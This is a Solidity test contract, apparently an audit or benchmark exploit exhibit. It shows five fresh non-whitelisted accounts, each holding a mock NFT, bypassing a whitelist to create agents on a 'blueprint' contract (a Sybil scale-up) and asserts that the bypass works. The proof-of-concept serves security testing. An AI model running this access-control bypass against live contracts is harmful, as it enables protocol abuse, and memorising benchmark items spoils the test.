// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L06_r1 is ExhibitHarness {
    MockERC721 public nft;

    function _setupProtocol() internal {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
    }

    function _oneSybil(uint256 pk, uint256 tokenId, string memory suffix) internal returns (bool ok) {
        address acct = vm.addr(pk);
        _attacker(acct);
        nft.mint(acct, tokenId);
        bytes32 pid = keccak256(abi.encodePacked("proj", suffix));
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (pid, "proposal", address(0), "https://app.crestal.network", tokenId)
        );
        vm.startPrank(acct);
        ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupProtocol();

        // Baseline: whitelisted path works (normal setup, one whitelisted user)
        blueprint.addWhitelistAddress(address(0xBEEF));
        vm.startPrank(address(0xBEEF));
        blueprint.createAgentWithWhitelistUsers(
            bytes32("wlproj"), "proposal", address(0), "https://app.crestal.network", 999
        );
        vm.stopPrank();

        uint256 before = blueprint.totalDeploymentRequest();

        // Sybil scale-up: 5 fresh non-whitelisted EOAs, each with an NFT, create agents
        bool ok1 = _oneSybil(0xA11CE1, 1, "1");
        bool ok2 = _oneSybil(0xA11CE2, 2, "2");
        bool ok3 = _oneSybil(0xA11CE3, 3, "3");
        bool ok4 = _oneSybil(0xA11CE4, 4, "4");
        bool ok5 = _oneSybil(0xA11CE5, 5, "5");

        assertTrue(ok1 && ok2 && ok3 && ok4 && ok5, "non-whitelisted agents blocked");

        uint256 created = blueprint.totalDeploymentRequest() - before;
        assertEq(created, 5, "expected 5 sybil agents");
        assertTrue(created > 1, "no sybil scale-up");
    }
}
